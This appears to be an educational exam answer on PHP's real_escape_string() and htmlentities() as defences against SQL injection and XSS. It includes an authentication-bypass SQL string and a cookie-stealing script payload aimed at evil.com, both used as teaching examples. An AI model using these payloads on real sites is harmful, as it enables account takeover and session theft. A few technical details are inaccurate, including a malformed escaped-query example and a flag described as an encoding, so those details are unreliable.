# Question E: Application Security — real\_escape\_string() and htmlentities()

## real\_escape\_string()

**real\_escape\_string()** is a PHP function (specifically `mysqli_real_escape_string()` or `PDO::quote()`) that prevents **SQL injection attacks** by escaping special characters in a string so that the string can be safely included in an SQL query.

### What it does

The function examines each character in the input string and, whenever it encounters a character that has a special meaning in SQL syntax, it prepends a backslash (`\`) to escape it. The characters that are typically escaped include:

- NUL byte (`\x00`)
- Newline (`\n`)
- Carriage return (`\r`)
- Backslash (`\`) — itself is escaped as `\\`
- Single quote (`'`) — escaped as `\'`
- Double quote (`"`) — escaped as `\"`
- The `Ctrl+Z` character (`\x1a`)

### How it prevents SQL injection

SQL injection occurs when untrusted user input is concatenated directly into an SQL query string, allowing an attacker to alter the query's structure. For example:

```php
// VULNERABLE — user input is directly inserted
$query = "SELECT * FROM users WHERE username = '" . $username . "' AND password = '" . $password . "'";
```

If an attacker enters `' OR '1'='1` as the username, the resulting query becomes:

```sql
SELECT * FROM users WHERE username = '' OR '1'='1' AND password = ''
```

This bypasses authentication entirely because `'1'='1'` is always true.

With `real\_escape\_string()`, the same input is transformed:

```php
$safe_username = mysqli_real_escape_string($connection, $username);
$query = "SELECT * FROM users WHERE username = '" . $safe_username . "' AND password = '" . $safe_password . "'";
```

The input `' OR '1'='1` is escaped to `\' OR \'1\'=\'1`, and the resulting query becomes:

```sql
SELECT * FROM users WHERE username = '\' OR \'1\'=\'1\'' AND password = ''
```

Now the single quotes are treated as literal characters rather than SQL string delimiters, so the query searches for a username that literally contains the string `\' OR \'1\'=\'1\'` — which will not match any user, and authentication is safely blocked.

### Important caveats

1. **Connection character set matters**: `real_escape_string()` escapes characters based on the current connection's character set. If the connection uses a multi-byte character set, certain character sequences can create vulnerabilities (e.g., the GBK-based "backslash double" attack). To avoid this, the connection should always be set to `utf8mb4` or `ascii`.

2. **Prepared statements are superior**: While `real_escape_string()` provides effective protection, the recommended best practice is to use **parameterised queries (prepared statements)**, which completely separate the SQL structure from the data and are immune to SQL injection regardless of input content.

3. **Scope of protection**: This function only escapes for SQL contexts. It has no effect on XSS, HTML rendering, or other injection vectors.

## htmlentities()

**htmlentities()** is a PHP function that prevents **Cross-Site Scripting (XSS) attacks** by converting every character in a string that has special meaning in HTML into its corresponding HTML entity.

### What it does

The function iterates over every character in the input string and replaces characters that are interpreted specially by HTML parsers with their HTML-encoded equivalents. The conversion covers all characters for which an HTML named entity exists (the full character set depends on the encoding, typically ISO-8859-1 or UTF-8):

| Original character | HTML entity |
|--------------------|-------------|
| `<`                | `&lt;`      |
| `>`                | `&gt;`      |
| `&`                | `&amp;`     |
| `"`                | `&quot;`    |
| `'`                | `&#039;`    |
| Non-ASCII chars    | `&#nnn;` or `&name;` |

For example:

```php
echo htmlentities("<script>alert('XSS')</script>");
// Output: &lt;script&gt;alert(&#039;XSS&#039;)&lt;/script&gt;
```

The browser renders this as literal text, not as executable HTML.

### How it prevents XSS

XSS occurs when an attacker injects malicious script (typically JavaScript) into a web page that is then rendered by other users' browsers. For example, consider a comment field on a blog:

```php
// VULNERABLE — user input is echoed directly into HTML
echo "<div class='comment'>" . $_GET['comment'] . "</div>";
```

If an attacker submits the value `<script>document.location='http://evil.com/?c='+document.cookie</script>`, the browser renders the `<script>` tag and executes the malicious JavaScript, stealing the victim's session cookies.

With `htmlentities()`:

```php
echo "<div class='comment'>" . htmlentities($_GET['comment']) . "</div>";
```

The browser receives:

```html
<div class='comment'>&lt;script&gt;document.location='http://evil.com/?c='+document.cookie&lt;/script&gt;</div>
```

The `<` and `>` characters are rendered as `&lt;` and `&gt;`, which the browser displays as the literal characters `<` and `>` on the page. The `<script>` tag is never interpreted as HTML, so no JavaScript is executed.

### Important caveats

1. **Encoding must be specified**: Always use the encoding parameter, typically `"UTF-8"` or `ENT_QUOTES`, to ensure consistent and complete conversion:
   ```php
   htmlentities($input, ENT_QUOTES | ENT_SUBSTITUTE, 'UTF-8');
   ```

2. **Context matters**: `htmlentities()` protects against XSS in the HTML body context, but different contexts require different encoding:
   - **HTML attribute context** (inside `"` or `'`): also escape `"`, `'`, and `>`
   - **JavaScript context** (inside `<script>` or `onerror=`): requires JavaScript escaping
   - **URL context** (inside `<a href="...">`): requires URL encoding (`urlencode()`)

3. **`htmlspecialchars()` as a lighter alternative**: For most cases, `htmlspecialchars()` is sufficient because it only converts the five most critical characters (`<`, `>`, `&`, `"`, `'`) rather than all HTML entities. This is usually all that is needed for XSS prevention.

4. **Defense-in-depth**: While encoding output is the primary defence against reflected and stored XSS, it should be combined with other measures such as Content Security Policy (CSP) headers, HTTP-only cookies, and input validation.

## Summary comparison

| Aspect | `real_escape_string()` | `htmlentities()` |
|--------|----------------------|------------------|
| **Attack prevented** | SQL Injection | Cross-Site Scripting (XSS) |
| **Context** | SQL query strings | HTML document output |
| **Mechanism** | Prepend `\` to special SQL characters | Convert special HTML characters to `&#...;` or `&name;` entities |
| **Key characters escaped** | `'`, `"`, `\`, NUL, `\n`, `\r` | `<`, `>`, `&`, `"`, `'` |
| **Layer of defence** | Data layer (database query construction) | Presentation layer (HTML rendering) |
| **Preferred modern alternative** | Prepared statements (parameterised queries) | Context-aware output encoding; frameworks with auto-escaping |

Both functions follow the same fundamental security principle: **never trust user input, and always encode or escape it according to the context in which it will be interpreted**. `real_escape_string()` escapes for SQL syntax, while `htmlentities()` escapes for HTML syntax. Using both in the same application provides protection against two distinct injection attack classes at their respective layers.
